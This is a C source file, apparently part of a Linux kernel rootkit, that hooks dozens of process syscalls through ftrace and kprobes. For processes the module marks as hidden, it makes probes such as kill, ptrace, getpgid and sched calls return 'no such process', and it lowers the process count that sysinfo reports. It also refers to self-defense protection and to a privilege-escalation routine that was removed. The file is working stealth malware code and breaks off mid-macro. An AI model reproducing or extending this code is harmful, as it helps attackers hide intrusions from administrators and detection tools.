/*
 * pid_probes.c — hide hidden processes from PID existence/info probes.
 *
 * Ported from upstream d959e76 (become_root.c) without the removed kill-59
 * privesc. >=4.17 uses ftrace syscall wrappers; <4.17 uses the kprobe
 * pre-handler backend (only int-contract, direct-arg hooks).
 */
#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hidden_pids.h"
#include "../include/pid_probes.h"
#include "../include/selfdefense.h"

#ifndef PRIO_PROCESS
#define PRIO_PROCESS 0
#endif

/* uapi/linux/ioprio.h: IOPRIO_WHO_PROCESS == 1 */
#define NCH_IOPRIO_WHO_PROCESS 1

static inline bool should_hide_pid_by_int(int pid)
{
    if (pid <= 0)
        return false;
    return is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid);
}

/* For ptrace/sched_getattr/etc. an explicit probe of the current task must
 * keep working (a hidden daemon checking itself shouldn't get ESRCH). */
static inline bool caller_is_hidden(void)
{
    if (!current)
        return false;
    return is_hidden_pid(current->pid) || is_hidden_pid(current->tgid) ||
           is_child_pid(current->pid) || is_child_pid(current->tgid);
}

/* True only when @pid's real_parent chain reaches current. Restricting the
 * kill exemption to real descendants keeps hidden shells able to signal
 * their own hidden children without opening a hidden-to-hidden oracle. */
static notrace bool pid_is_descendant_of_current(int pid)
{
    struct task_struct *p;
    struct pid *pidp;
    bool ret = false;
    int depth = 0;

    rcu_read_lock();
    pidp = find_vpid(pid);
    p = pidp ? pid_task(pidp, PIDTYPE_PID) : NULL;
    while (p && depth++ < 64) {
        if (p == current) {
            ret = true;
            break;
        }
        if (p->pid == 1)
            break;
        p = rcu_dereference(p->real_parent);
    }
    rcu_read_unlock();
    return ret;
}

static inline bool should_hide_probe(int pid)
{
    if (pid <= 0)
        return false;
    if (pid == current->pid || pid == current->tgid)
        return false;
    return should_hide_pid_by_int(pid);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)

static asmlinkage long (*orig_kill)(const struct pt_regs *);
static asmlinkage long (*orig_getpgid)(const struct pt_regs *);
static asmlinkage long (*orig_getpgrp)(const struct pt_regs *);
static asmlinkage long (*orig_getpriority)(const struct pt_regs *);
static asmlinkage long (*orig_getsid)(const struct pt_regs *);
static asmlinkage long (*orig_pidfd_open)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getaffinity)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getparam)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getscheduler)(const struct pt_regs *);
static asmlinkage long (*orig_sched_rr_get_interval)(const struct pt_regs *);
static asmlinkage long (*orig_sysinfo)(const struct pt_regs *);

static notrace asmlinkage long hook_kill(const struct pt_regs *regs)
{
    int pid = (int)regs->di;

    /* Any signal number is the same existence oracle as kill(pid, 0):
     * Linux checks existence before validating sig. */
    if (should_hide_probe(pid) &&
        !(caller_is_hidden() && pid_is_descendant_of_current(pid)))
        return -ESRCH;
    if (!orig_kill)
        return -ENOSYS;
    return orig_kill(regs);
}

static notrace asmlinkage long hook_getpgid(const struct pt_regs *regs)
{
    int pid = (int)regs->di;

    /* pid 0 asks for the caller's own pgid: no external target to hide,
     * and hiding it breaks bash 4.x job-control init on hidden shells. */
    if (pid > 0 && should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_getpgid)
        return -ENOSYS;
    return orig_getpgid(regs);
}

static notrace asmlinkage long hook_getpriority(const struct pt_regs *regs)
{
    if ((int)regs->di == PRIO_PROCESS && should_hide_probe((int)regs->si))
        return -ESRCH;
    if (!orig_getpriority)
        return -ENOSYS;
    return orig_getpriority(regs);
}

static notrace asmlinkage long hook_getpgrp(const struct pt_regs *regs)
{
    /* getpgrp takes no target pid; always answer for the caller. */
    if (!orig_getpgrp)
        return -ENOSYS;
    return orig_getpgrp(regs);
}

static notrace asmlinkage long hook_getsid(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->di))
        return -ESRCH;
    if (!orig_getsid)
        return -ENOSYS;
    return orig_getsid(regs);
}

static notrace asmlinkage long hook_pidfd_open(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->di))
        return -ESRCH;
    if (!orig_pidfd_open)
        return -ENOSYS;
    return orig_pidfd_open(regs);
}

static notrace asmlinkage long hook_sched_getaffinity(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->di))
        return -ESRCH;
    if (!orig_sched_getaffinity)
        return -ENOSYS;
    return orig_sched_getaffinity(regs);
}

static notrace asmlinkage long hook_sched_getparam(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->di))
        return -ESRCH;
    if (!orig_sched_getparam)
        return -ENOSYS;
    return orig_sched_getparam(regs);
}

static notrace asmlinkage long hook_sched_getscheduler(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->di))
        return -ESRCH;
    if (!orig_sched_getscheduler)
        return -ENOSYS;
    return orig_sched_getscheduler(regs);
}

static notrace asmlinkage long hook_sched_rr_get_interval(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->di))
        return -ESRCH;
    if (!orig_sched_rr_get_interval)
        return -ENOSYS;
    return orig_sched_rr_get_interval(regs);
}

static notrace long pid_probes_sysinfo(const struct pt_regs *regs,
                                         void __user *user_info,
                                         asmlinkage long (*orig)(const struct pt_regs *))
{
    struct sysinfo *kinfo;
    long ret;
    int hidden_nr;

    if (!user_info || !orig)
        return orig ? orig(regs) : -ENOSYS;

    ret = orig(regs);
    if (ret != 0)
        return ret;

    /* HARDENED_USERCOPY: keep the buffer slab-allocated. */
    kinfo = kmalloc(sizeof(*kinfo), GFP_KERNEL);
    if (!kinfo)
        return -ENOMEM;
    if (copy_from_user(kinfo, user_info, sizeof(*kinfo)) != 0) {
        kfree(kinfo);
        return -EFAULT;
    }

    hidden_nr = hidden_live_count();
    if (hidden_nr > 0 && kinfo->procs > (unsigned long)hidden_nr)
        kinfo->procs -= hidden_nr;

    if (copy_to_user(user_info, kinfo, sizeof(*kinfo)) != 0) {
        kfree(kinfo);
        return -EFAULT;
    }
    kfree(kinfo);
    return ret;
}

struct pid_probes_compat_sysinfo {
    s32 uptime;
    u32 loads[3];
    u32 totalram;
    u32 freeram;
    u32 sharedram;
    u32 bufferram;
    u32 totalswap;
    u32 freeswap;
    u16 procs;
    u16 pad;
    u32 totalhigh;
    u32 freehigh;
    u32 mem_unit;
    char _f[8];
};

static notrace long pid_probes_sysinfo_compat(const struct pt_regs *regs,
                                               void __user *user_info,
                                               asmlinkage long (*orig)(const struct pt_regs *))
{
    struct pid_probes_compat_sysinfo *kinfo;
    long ret;
    int hidden_nr;

    if (!user_info || !orig)
        return orig ? orig(regs) : -ENOSYS;

    ret = orig(regs);
    if (ret != 0)
        return ret;

    kinfo = kmalloc(sizeof(*kinfo), GFP_KERNEL);
    if (!kinfo)
        return -ENOMEM;
    if (copy_from_user(kinfo, user_info, sizeof(*kinfo)) != 0) {
        kfree(kinfo);
        return -EFAULT;
    }

    hidden_nr = hidden_live_count();
    if (hidden_nr > 0 && kinfo->procs > hidden_nr)
        kinfo->procs -= hidden_nr;

    if (copy_to_user(user_info, kinfo, sizeof(*kinfo)) != 0) {
        kfree(kinfo);
        return -EFAULT;
    }
    kfree(kinfo);
    return ret;
}

static notrace asmlinkage long hook_sysinfo(const struct pt_regs *regs)
{
    return pid_probes_sysinfo(regs, (void __user *)regs->di, orig_sysinfo);
}

static asmlinkage long (*orig_sysinfo_compat_ia32)(const struct pt_regs *);

static notrace asmlinkage long hook_sysinfo_compat_ia32(const struct pt_regs *regs)
{
    return pid_probes_sysinfo_compat(regs, (void __user *)regs->bx,
                                     orig_sysinfo_compat_ia32);
}

#define DEFINE_PID_HOOK(name, arg) \
static asmlinkage long (*orig_##name)(const struct pt_regs *); \
static notrace asmlinkage long hook_##name(const struct pt_regs *regs) \
{ \
    if (should_hide_probe((int)(arg))) \
        return -ESRCH; \
    if (!orig_##name) \
        return -ENOSYS; \
    return orig_##name(regs); \
}

DEFINE_PID_HOOK(tkill, regs->di)
DEFINE_PID_HOOK(rt_sigqueueinfo, regs->di)
DEFINE_PID_HOOK(prlimit64, regs->di)
DEFINE_PID_HOOK(sched_setaffinity, regs->di)
DEFINE_PID_HOOK(sched_setscheduler, regs->di)
DEFINE_PID_HOOK(sched_setparam, regs->di)
DEFINE_PID_HOOK(sched_setattr, regs->di)
DEFINE_PID_HOOK(setpgid, regs->di)
DEFINE_PID_HOOK(ptrace, regs->si)
DEFINE_PID_HOOK(process_vm_readv, regs->di)
DEFINE_PID_HOOK(process_vm_writev, regs->di)
DEFINE_PID_HOOK(migrate_pages, regs->di)
DEFINE_PID_HOOK(move_pages, regs->di)
DEFINE_PID_HOOK(sched_getattr, regs->di)
DEFINE_PID_HOOK(get_robust_list, regs->di)
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,16,0)
DEFINE_PID_HOOK(perf_event_open, regs->si)
#endif

static asmlinkage long (*orig_ioprio_set)(const struct pt_regs *);
static notrace asmlinkage long hook_ioprio_set(const struct pt_regs *regs)
{
    if ((int)regs->di == NCH_IOPRIO_WHO_PROCESS &&
        should_hide_probe((int)regs->si))
        return -ESRCH;
    if (!orig_ioprio_set)
        return -ENOSYS;
    return orig_ioprio_set(regs);
}

static asmlinkage long (*orig_ioprio_get)(const struct pt_regs *);
static notrace asmlinkage long hook_ioprio_get(const struct pt_regs *regs)
{
    if ((int)regs->di == NCH_IOPRIO_WHO_PROCESS &&
        should_hide_probe((int)regs->si))
        return -ESRCH;
    if (!orig_ioprio_get)
        return -ENOSYS;
    return orig_ioprio_get(regs);
}

static asmlinkage long (*orig_tgkill)(const struct pt_regs *);
static notrace asmlinkage long hook_tgkill(const struct pt_regs *regs)
{
    if (should_hide_probe((int)regs->di) || should_hide_probe((int)regs->si))
        return -ESRCH;
    if (!orig_tgkill)
        return -ENOSYS;
    return orig_tgkill(regs);
}

static asmlinkage long (*orig_rt_tgsigqueueinfo)(const struct pt_regs *);
static notrace asmlinkage long hook_rt_tgsigqueueinfo(const struct pt_regs *regs)
{
    if (should_hide_probe((int)regs->di) || should_hide_probe((int)regs->si))
        return -ESRCH;
    if (!orig_rt_tgsigqueueinfo)
        return -ENOSYS;
    return orig_rt_tgsigqueueinfo(regs);
}

static asmlinkage long (*orig_kcmp)(const struct pt_regs *);
static notrace asmlinkage long hook_kcmp(const struct pt_regs *regs)
{
    if (should_hide_probe((int)regs->di) || should_hide_probe((int)regs->si))
        return -ESRCH;
    if (!orig_kcmp)
        return -ENOSYS;
    return orig_kcmp(regs);
}

static asmlinkage long (*orig_setpriority)(const struct pt_regs *);
static notrace asmlinkage long hook_setpriority(const struct pt_regs *regs)
{
    if ((int)regs->di == PRIO_PROCESS && should_hide_probe((int)regs->si))
        return -ESRCH;
    if (!orig_setpriority)
        return -ENOSYS;
    return orig_setpriority(regs);
}

static asmlinkage long (*orig_kill_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_getpgid_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_getpriority_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_getpgrp_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_getsid_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_pidfd_open_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getaffinity_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getparam_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getscheduler_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_sched_rr_get_interval_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_sysinfo_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_setpriority_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_ptrace_ia32)(const struct pt_regs *);

static notrace asmlinkage long hook_kill_ia32(const struct pt_regs *regs)
{
    int pid = (int)regs->bx;

    if (should_hide_probe(pid) &&
        !(caller_is_hidden() && pid_is_descendant_of_current(pid)))
        return -ESRCH;
    if (!orig_kill_ia32)
        return -ENOSYS;
    return orig_kill_ia32(regs);
}

static notrace asmlinkage long hook_getpgid_ia32(const struct pt_regs *regs)
{
    int pid = (int)regs->bx;

    if (pid > 0 && should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_getpgid_ia32)
        return -ENOSYS;
    return orig_getpgid_ia32(regs);
}

static notrace asmlinkage long hook_getpriority_ia32(const struct pt_regs *regs)
{
    if ((int)regs->bx == PRIO_PROCESS && should_hide_probe((int)regs->cx))
        return -ESRCH;
    if (!orig_getpriority_ia32)
        return -ENOSYS;
    return orig_getpriority_ia32(regs);
}

static notrace asmlinkage long hook_getpgrp_ia32(const struct pt_regs *regs)
{
    if (!orig_getpgrp_ia32)
        return -ENOSYS;
    return orig_getpgrp_ia32(regs);
}

static notrace asmlinkage long hook_getsid_ia32(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->bx))
        return -ESRCH;
    if (!orig_getsid_ia32)
        return -ENOSYS;
    return orig_getsid_ia32(regs);
}

static notrace asmlinkage long hook_pidfd_open_ia32(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->bx))
        return -ESRCH;
    if (!orig_pidfd_open_ia32)
        return -ENOSYS;
    return orig_pidfd_open_ia32(regs);
}

static notrace asmlinkage long hook_sched_getaffinity_ia32(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->bx))
        return -ESRCH;
    if (!orig_sched_getaffinity_ia32)
        return -ENOSYS;
    return orig_sched_getaffinity_ia32(regs);
}

static notrace asmlinkage long hook_sched_getparam_ia32(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->bx))
        return -ESRCH;
    if (!orig_sched_getparam_ia32)
        return -ENOSYS;
    return orig_sched_getparam_ia32(regs);
}

static notrace asmlinkage long hook_sched_getscheduler_ia32(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->bx))
        return -ESRCH;
    if (!orig_sched_getscheduler_ia32)
        return -ENOSYS;
    return orig_sched_getscheduler_ia32(regs);
}

static notrace asmlinkage long hook_sched_rr_get_interval_ia32(const struct pt_regs *regs)
{
    if (should_hide_pid_by_int((int)regs->bx))
        return -ESRCH;
    if (!orig_sched_rr_get_interval_ia32)
        return -ENOSYS;
    return orig_sched_rr_get_interval_ia32(regs);
}

static notrace asmlinkage long hook_sysinfo_ia32(const struct pt_regs *regs)
{
    return pid_probes_sysinfo(regs, (void __user *)regs->bx, orig_sysinfo_ia32);
}

#define DEFINE_PID_HOOK_IA32_1(name, arg) \
static asmlinkage long (*orig_##name##_ia32)(const struct pt_regs *); \
static notrace asmlinkage long hook_##name##_ia32(const struct pt_regs *regs) \
{ \
    if (should_hide_probe((int)(arg))) \
        return -ESRCH; \
    if (!orig_##name##_ia32) \
        return -ENOSYS; \
    return orig_##name##_ia32(regs); \
}

#define DEFINE_PID_HOOK_IA32_2(name, a1, a2) \
static asmlinkage long (*orig_##name##_ia32)(const struct pt_regs *); \
static notrace asmlinkage long hook_##name##_ia32(const struct pt_regs *regs) \
{ \
    if (should_hide_probe((int)(a1)) || should_hide_probe((int)(a2))) \
        return -ESRCH; \
    if (!orig_##name##_ia32) \
        return -ENOSYS; \
    return orig_##name##_ia32(regs); \
}

DEFINE_PID_HOOK_IA32_1(tkill, regs->bx)
DEFINE_PID_HOOK_IA32_1(rt_sigqueueinfo, regs->bx)
DEFINE_PID_HOOK_IA32_1(prlimit64, regs->bx)
DEFINE_PID_HOOK_IA32_1(sched_setaffinity, regs->bx)
DEFINE_PID_HOOK_IA32_1(sched_setscheduler, regs->bx)
DEFINE_PID_HOOK_IA32_1(sched_setparam, regs->bx)
DEFINE_PID_HOOK_IA32_1(sched_setattr, regs->bx)
DEFINE_PID_HOOK_IA32_1(setpgid, regs->bx)
DEFINE_PID_HOOK_IA32_1(process_vm_readv, regs->bx)
DEFINE_PID_HOOK_IA32_1(process_vm_writev, regs->bx)
DEFINE_PID_HOOK_IA32_1(migrate_pages, regs->bx)
DEFINE_PID_HOOK_IA32_1(move_pages, regs->bx)
DEFINE_PID_HOOK_IA32_1(sched_getattr, regs->bx)
DEFINE_PID_HOOK_IA32_1(get_robust_list, regs->bx)
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,16,0)
DEFINE_PID_HOOK_IA32_1(perf_event_open, regs->cx)
#endif

static asmlinkage long (*orig_ioprio_set_ia32)(const struct pt_regs *);
static notrace asmlinkage long hook_ioprio_set_ia32(const struct pt_regs *regs)
{
    if ((int)regs->bx == NCH_IOPRIO_WHO_PROCESS &&
        should_hide_probe((int)regs->cx))
        return -ESRCH;
    if (!orig_ioprio_set_ia32)
        return -ENOSYS;
    return orig_ioprio_set_ia32(regs);
}

static asmlinkage long (*orig_ioprio_get_ia32)(const struct pt_regs *);
static notrace asmlinkage long hook_ioprio_get_ia32(const struct pt_regs *regs)
{
    if ((int)regs->bx == NCH_IOPRIO_WHO_PROCESS &&
        should_hide_probe((int)regs->cx))
        return -ESRCH;
    if (!orig_ioprio_get_ia32)
        return -ENOSYS;
    return orig_ioprio_get_ia32(regs);
}
DEFINE_PID_HOOK_IA32_2(tgkill, regs->bx, regs->cx)
DEFINE_PID_HOOK_IA32_2(rt_tgsigqueueinfo, regs->bx, regs->cx)
DEFINE_PID_HOOK_IA32_2(kcmp, regs->bx, regs->cx)
DEFINE_PID_HOOK_IA32_1(sched_getaffinity_compat, regs->bx)
DEFINE_PID_HOOK_IA32_1(sched_setaffinity_compat, regs->bx)
DEFINE_PID_HOOK_IA32_1(sched_rr_get_interval_time32, regs->bx)
DEFINE_PID_HOOK_IA32_1(rt_sigqueueinfo_compat, regs->bx)
DEFINE_PID_HOOK_IA32_2(rt_tgsigqueueinfo_compat, regs->bx, regs->cx)
DEFINE_PID_HOOK_IA32_1(ptrace_compat, regs->cx)
DEFINE_PID_HOOK_IA32_1(get_robust_list_compat, regs->bx)

static notrace asmlinkage long hook_setpriority_ia32(const struct pt_regs *regs)
{
    if ((int)regs->bx == PRIO_PROCESS && should_hide_probe((int)regs->cx))
        return -ESRCH;
    if (!orig_setpriority_ia32)
        return -ENOSYS;
    return orig_setpriority_ia32(regs);
}

static notrace asmlinkage long hook_ptrace_ia32(const struct pt_regs *regs)
{
    if (should_hide_probe((int)regs->cx))
        return -ESRCH;
    if (!orig_ptrace_ia32)
        return -ENOSYS;
    return orig_ptrace_ia32(regs);
}

static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_kill",                    hook_kill,                    &orig_kill),
    HOOK("__x64_sys_getpgid",                 hook_getpgid,                 &orig_getpgid),
    HOOK("__x64_sys_getpriority",             hook_getpriority,             &orig_getpriority),
    HOOK("__x64_sys_getpgrp",                 hook_getpgrp,                 &orig_getpgrp),
    HOOK("__x64_sys_getsid",                  hook_getsid,                  &orig_getsid),
    HOOK("__x64_sys_pidfd_open",              hook_pidfd_open,              &orig_pidfd_open),
    HOOK("__x64_sys_sched_getaffinity",       hook_sched_getaffinity,       &orig_sched_getaffinity),
    HOOK("__x64_sys_sched_getparam",          hook_sched_getparam,          &orig_sched_getparam),
    HOOK("__x64_sys_sched_getscheduler",      hook_sched_getscheduler,      &orig_sched_getscheduler),
    HOOK("__x64_sys_sched_rr_get_interval",   hook_sched_rr_get_interval,   &orig_sched_rr_get_interval),
    HOOK("__x64_sys_sysinfo",                 hook_sysinfo,                 &orig_sysinfo),
    HOOK("__x64_sys_tkill",                   hook_tkill,                   &orig_tkill),
    HOOK("__x64_sys_tgkill",                  hook_tgkill,                  &orig_tgkill),
    HOOK("__x64_sys_rt_sigqueueinfo",         hook_rt_sigqueueinfo,         &orig_rt_sigqueueinfo),
    HOOK("__x64_sys_rt_tgsigqueueinfo",       hook_rt_tgsigqueueinfo,       &orig_rt_tgsigqueueinfo),
    HOOK("__x64_sys_prlimit64",               hook_prlimit64,               &orig_prlimit64),
    HOOK("__x64_sys_setpriority",             hook_setpriority,             &orig_setpriority),
    HOOK("__x64_sys_sched_setaffinity",       hook_sched_setaffinity,       &orig_sched_setaffinity),
    HOOK("__x64_sys_sched_setscheduler",      hook_sched_setscheduler,      &orig_sched_setscheduler),
    HOOK("__x64_sys_sched_setparam",          hook_sched_setparam,          &orig_sched_setparam),
    HOOK("__x64_sys_sched_setattr",           hook_sched_setattr,           &orig_sched_setattr),
    HOOK("__x64_sys_setpgid",                 hook_setpgid,                 &orig_setpgid),
    HOOK("__x64_sys_ptrace",                  hook_ptrace,                  &orig_ptrace),
    HOOK("__x64_sys_process_vm_readv",        hook_process_vm_readv,        &orig_process_vm_readv),
    HOOK("__x64_sys_process_vm_writev",       hook_process_vm_writev,       &orig_process_vm_writev),
    HOOK("__x64_sys_kcmp",                    hook_kcmp,                    &orig_kcmp),
    HOOK("__x64_sys_migrate_pages",           hook_migrate_pages,           &orig_migrate_pages),
    HOOK("__x64_sys_move_pages",              hook_move_pages,              &orig_move_pages),
    HOOK("__x64_sys_sched_getattr",           hook_sched_getattr,           &orig_sched_getattr),
    HOOK("__x64_sys_get_robust_list",         hook_get_robust_list,         &orig_get_robust_list),
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,16,0)
    /* kernel/events/core.c is built with CFLAGS_REMOVE_ftrace through 5.15,
     * so __x64_sys_perf_event_open has no ftrace call site before 5.16. */
    HOOK("__x64_sys_perf_event_open",         hook_perf_event_open,         &orig_perf_event_open),
#endif
    HOOK("__x64_sys_ioprio_set",              hook_ioprio_set,              &orig_ioprio_set),
    HOOK("__x64_sys_ioprio_get",              hook_ioprio_get,              &orig_ioprio_get),

    HOOK("__ia32_sys_kill",                   hook_kill_ia32,               &orig_kill_ia32),
    HOOK("__ia32_sys_getpgid",                hook_getpgid_ia32,            &orig_getpgid_ia32),
    HOOK("__ia32_sys_getpriority",            hook_getpriority_ia32,        &orig_getpriority_ia32),
    HOOK("__ia32_sys_getpgrp",                hook_getpgrp_ia32,            &orig_getpgrp_ia32),
    HOOK("__ia32_sys_getsid",                 hook_getsid_ia32,             &orig_getsid_ia32),
    HOOK("__ia32_sys_pidfd_open",             hook_pidfd_open_ia32,         &orig_pidfd_open_ia32),
    HOOK("__ia32_sys_sched_getaffinity",      hook_sched_getaffinity_ia32,  &orig_sched_getaffinity_ia32),
    HOOK("__ia32_sys_sched_getparam",         hook_sched_getparam_ia32,     &orig_sched_getparam_ia32),
    HOOK("__ia32_sys_sched_getscheduler",     hook_sched_getscheduler_ia32, &orig_sched_getscheduler_ia32),
    HOOK("__ia32_sys_sched_rr_get_interval",  hook_sched_rr_get_interval_ia32, &orig_sched_rr_get_interval_ia32),
    HOOK("__ia32_sys_sysinfo",                hook_sysinfo_ia32,            &orig_sysinfo_ia32),
    HOOK("__ia32_sys_tkill",                  hook_tkill_ia32,              &orig_tkill_ia32),
    HOOK("__ia32_sys_tgkill",                 hook_tgkill_ia32,             &orig_tgkill_ia32),
    HOOK("__ia32_sys_rt_sigqueueinfo",        hook_rt_sigqueueinfo_ia32,    &orig_rt_sigqueueinfo_ia32),
    HOOK("__ia32_sys_rt_tgsigqueueinfo",      hook_rt_tgsigqueueinfo_ia32,  &orig_rt_tgsigqueueinfo_ia32),
    HOOK("__ia32_sys_prlimit64",              hook_prlimit64_ia32,          &orig_prlimit64_ia32),
    HOOK("__ia32_sys_setpriority",            hook_setpriority_ia32,        &orig_setpriority_ia32),
    HOOK("__ia32_sys_sched_setaffinity",      hook_sched_setaffinity_ia32,  &orig_sched_setaffinity_ia32),
    HOOK("__ia32_sys_sched_setscheduler",     hook_sched_setscheduler_ia32, &orig_sched_setscheduler_ia32),
    HOOK("__ia32_sys_sched_setparam",         hook_sched_setparam_ia32,     &orig_sched_setparam_ia32),
    HOOK("__ia32_sys_sched_setattr",          hook_sched_setattr_ia32,      &orig_sched_setattr_ia32),
    HOOK("__ia32_sys_setpgid",                hook_setpgid_ia32,            &orig_setpgid_ia32),
    HOOK("__ia32_sys_ptrace",                 hook_ptrace_ia32,             &orig_ptrace_ia32),
    HOOK("__ia32_sys_process_vm_readv",       hook_process_vm_readv_ia32,   &orig_process_vm_readv_ia32),
    HOOK("__ia32_sys_process_vm_writev",      hook_process_vm_writev_ia32,  &orig_process_vm_writev_ia32),
    HOOK("__ia32_sys_kcmp",                   hook_kcmp_ia32,               &orig_kcmp_ia32),
    HOOK("__ia32_sys_migrate_pages",          hook_migrate_pages_ia32,      &orig_migrate_pages_ia32),
    HOOK("__ia32_sys_move_pages",             hook_move_pages_ia32,         &orig_move_pages_ia32),
    HOOK("__ia32_sys_sched_getattr",          hook_sched_getattr_ia32,      &orig_sched_getattr_ia32),
    HOOK("__ia32_sys_get_robust_list",        hook_get_robust_list_ia32,    &orig_get_robust_list_ia32),
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,16,0)
    HOOK("__ia32_sys_perf_event_open",        hook_perf_event_open_ia32,    &orig_perf_event_open_ia32),
#endif
    HOOK("__ia32_sys_ioprio_set",             hook_ioprio_set_ia32,         &orig_ioprio_set_ia32),
    HOOK("__ia32_sys_ioprio_get",             hook_ioprio_get_ia32,         &orig_ioprio_get_ia32),
    HOOK("__ia32_compat_sys_ptrace",          hook_ptrace_compat_ia32,      &orig_ptrace_compat_ia32),
    HOOK("__ia32_compat_sys_get_robust_list", hook_get_robust_list_compat_ia32, &orig_get_robust_list_compat_ia32),
    HOOK("__ia32_compat_sys_rt_sigqueueinfo", hook_rt_sigqueueinfo_compat_ia32, &orig_rt_sigqueueinfo_compat_ia32),
    HOOK("__ia32_compat_sys_rt_tgsigqueueinfo", hook_rt_tgsigqueueinfo_compat_ia32, &orig_rt_tgsigqueueinfo_compat_ia32),
    HOOK("__ia32_compat_sys_sched_getaffinity", hook_sched_getaffinity_compat_ia32, &orig_sched_getaffinity_compat_ia32),
    HOOK("__ia32_sys_sched_rr_get_interval_time32", hook_sched_rr_get_interval_time32_ia32, &orig_sched_rr_get_interval_time32_ia32),
    HOOK("__ia32_compat_sys_sched_setaffinity", hook_sched_setaffinity_compat_ia32, &orig_sched_setaffinity_compat_ia32),
    HOOK("__ia32_compat_sys_sysinfo",         hook_sysinfo_compat_ia32,     &orig_sysinfo_compat_ia32),
};

#if LINUX_VERSION_CODE < KERNEL_VERSION(5,16,0)
/* 4.17..5.15: kernel/events/core.c is built without ftrace instrumentation,
 * so the ftrace IPMODIFY row above cannot attach. A plain kprobe can still
 * intercept the syscall wrapper; instead of skipping the original (which
 * needs the INT3 skip-trampoline dance), rewrite the hidden pid argument to
 * a guaranteed-unallocated pid. The real syscall then returns -ESRCH with
 * the same errno as every other PID oracle, and no perf event is created. */
static void notrace nch_perf_kp_post(struct kprobe *p, struct pt_regs *regs,
                                     unsigned long flags)
{
    (void)p; (void)regs; (void)flags;
}

static int notrace nch_perf_kp_pre(struct kprobe *p, struct pt_regs *regs)
{
    struct pt_regs *inner = (struct pt_regs *)regs->di;

    (void)p;
    if (!inner)
        return 0;
    if (should_hide_probe((int)inner->si))
        inner->si = 0x7fffffffUL;   /* > pid_max: find_vpid -> -ESRCH */
    return 0;
}

static int notrace nch_perf_ia32_kp_pre(struct kprobe *p, struct pt_regs *regs)
{
    struct pt_regs *inner = (struct pt_regs *)regs->di;

    (void)p;
    if (!inner)
        return 0;
    if (should_hide_probe((int)inner->cx))
        inner->cx = 0x7fffffffUL;
    return 0;
}

static struct kprobe nch_perf_kp;
static struct kprobe nch_perf_ia32_kp;
static bool nch_perf_kp_on;
static bool nch_perf_ia32_kp_on;

static void nch_perf_kprobe_install_one(struct kprobe *kp, const char *sym,
                                        kprobe_pre_handler_t pre)
{
    unsigned long addr = (unsigned long)resolve_sym(sym);

    if (!addr) {
        pr_err("net: perf_event_open kprobe %s unresolved\n", sym);
        return;
    }
    memset(kp, 0, sizeof(*kp));
    kp->addr = (kprobe_opcode_t *)addr;
    kp->pre_handler = pre;
    kp->post_handler = nch_perf_kp_post;   /* suppress OPTPROBES */
    sd_protect_addr_named(addr, sym);
    if (register_kprobe(kp) == 0) {
        if (kp == &nch_perf_kp)
            nch_perf_kp_on = true;
        else
            nch_perf_ia32_kp_on = true;
    } else {
        pr_err("net: perf_event_open kprobe %s registration failed\n", sym);
    }
}

static void nch_perf_kprobes_install(void)
{
    nch_perf_kprobe_install_one(&nch_perf_kp, "__x64_sys_perf_event_open",
                                nch_perf_kp_pre);
    nch_perf_kprobe_install_one(&nch_perf_ia32_kp,
                                "__ia32_sys_perf_event_open",
                                nch_perf_ia32_kp_pre);
}

static void nch_perf_kprobes_remove(void)
{
    if (nch_perf_kp_on) {
        unregister_kprobe(&nch_perf_kp);
        nch_perf_kp_on = false;
    }
    if (nch_perf_ia32_kp_on) {
        unregister_kprobe(&nch_perf_ia32_kp);
        nch_perf_ia32_kp_on = false;
    }
}
#endif /* 4.17 <= version < 5.16 */

#else  /* <4.17: kprobe backend, INT3-safe direct-arg hooks */

static notrace int hook_kill_kp(struct pt_regs *regs)
{
    int pid = (int)regs->di;

    if (should_hide_probe(pid) &&
        !(caller_is_hidden() && pid_is_descendant_of_current(pid)))
        return -ESRCH;
    return 0;
}

static notrace int hook_getpgid_kp(struct pt_regs *regs)
{
    int pid = (int)regs->di;

    return (pid > 0 && should_hide_pid_by_int(pid)) ? -ESRCH : 0;
}

static notrace int hook_getpgrp_kp(struct pt_regs *regs)
{
    (void)regs;
    return 0;
}

static notrace int hook_getpriority_kp(struct pt_regs *regs)
{
    if ((int)regs->di == PRIO_PROCESS &&
        should_hide_pid_by_int((int)regs->si))
        return -ESRCH;
    return 0;
}

#define DEFINE_PID_KP_1(name, arg) \
static notrace int hook_##name##_kp(struct pt_regs *regs) \
{ \
    return should_hide_probe((int)(arg)) ? -ESRCH : 0; \
}

#define DEFINE_PID_KP_OLD(name, arg) \
